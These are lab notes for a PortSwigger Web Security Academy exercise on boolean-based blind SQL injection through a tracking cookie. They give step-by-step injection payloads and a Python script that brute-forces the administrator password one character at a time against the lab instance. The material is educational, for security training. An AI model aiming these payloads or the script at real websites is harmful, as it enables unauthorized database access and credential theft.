---
title: "Blind SQL Injection with Conditional Responses | PortSwigger"
description: >-
  Blind SQL Injection with Conditional Responses notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blind SQL Injection with Conditional Responses

### Blind SQL Injection with Conditional Responses

{% embed URL="https://portswigger.net/web-security/SQL-injection/blind/lab-conditional-responses" %}

**Context / vulnerability:** the value of a tracking cookie (`TrackingId`) is injected into a server-side SQL query. The query does not directly return any result or errors, but the page displays **"Welcome back!"** if the query returns at least one line. This allows a **condition-based blind SQL injection** (boolean-based): we test true/false assertions and we observe the presence/absence of the message to extract data.

**Lab goal:** extract the password from the `administrator` user and log in as administrator.

#### Technique (Key Phases and Payloads)

1. **Basic stability tests / columns**

    ```sql
    ' ORDER BY 1-- -
    ' ORDER BY 2-- -
    ```

* (can detect error behaviour if useful)

<figure><img src="../../.gitbook/assets/{12E7D909-400E-46A7-90DF-31978D55988B}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{C69AAE08-1CBE-4908-B874-34D8CF90572E}.png" alt=""><figcaption></figcaption></figure>

2. **Verification of a true/false condition (failure string control)**

    ```sql
    ' AND (SELECT 'a') = 'a'-- -
    ' AND (SELECT 'a') = 'b'-- -
    ```

* the first must trigger `Welcome back!`, the second must not.

3. **Check existence of a `administrator` user**

    ```sql
    ' AND (SELECT 'a' FROM users WHERE username='administrator') = 'a'-- -
    ```

* if `Welcome back!` appears, the subquery returned a row.
4. **Extract character by character (substrings)**
* **User name (e.g.) **

       ```sql
       ' AND (SELECT SUBSTRING(username,1,1) FROM users WHERE username='administrator') = 'a'-- -
       ```
* **Password (e.g.) **

       ```
       ' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator') = 'a'-- -
       ```

iterate positions/values to reconstruct the string.
5. **Find the length (example: test length = 20) **

    ```sql
    ' AND (SELECT SUBSTRING(username,1,1) FROM users WHERE username='administrator' AND LENGTH(password)=20) = 'a'-- -
    ```

    adapt this depending on the DBMS (`LENGTH` / `LEN` / `LENGTH()`).

### Automation Script (Python)

" The provided script automates a character-by-character brute force by modifying the `TrackingId` cookie.

```sql
from pwn import *
import requests, signal, time, pdb, sys, string

def def_handler(sig, frame):
    print("/nExiting.../n")
    sys.exit(1)

# Ctrl + C
signal.signal(signal.SIGINT, def_handler)

main_url = "https://0ac1002b042e505b810c253d007c0076.web-security-academy.net/"
characters = string.printable

def makeRequest():

    password = ""

    p1 = log.progress("Brute Force")
    p1.status("Starting brute force attack")
    time.sleep(2)

    p2 = log.progress("Password")

    for position in range(1, 21):
        for character in characters:

            cookies = {
                'TrackingId': f"lRU8Ekyqctl6Yr6A' and (select substring(password,{position},1) from users where username='administrator')='{character}",
                'Session': 'zAVTpTyb3sYA5keYIro3aDUqsp6h780H'
            }
            p1.status(cookies['TrackingId'])
            try:
                r = requests.get(main_url, cookies=cookies)
                if "Welcome back!" in r.text:
                    password += character
                    p2.status(password)
                    break
            except requests.exceptions.RequestException as e:
                p1.failure(f"Request failed: {e}")
                sys.exit(1)

if __name__ == '__main__':
    makeRequest()
```

<figure><img src="../../.gitbook/assets/{42AEA698-FE53-4F97-A832-48AF89477FAE}.png" alt=""><figcaption></figcaption></figure>
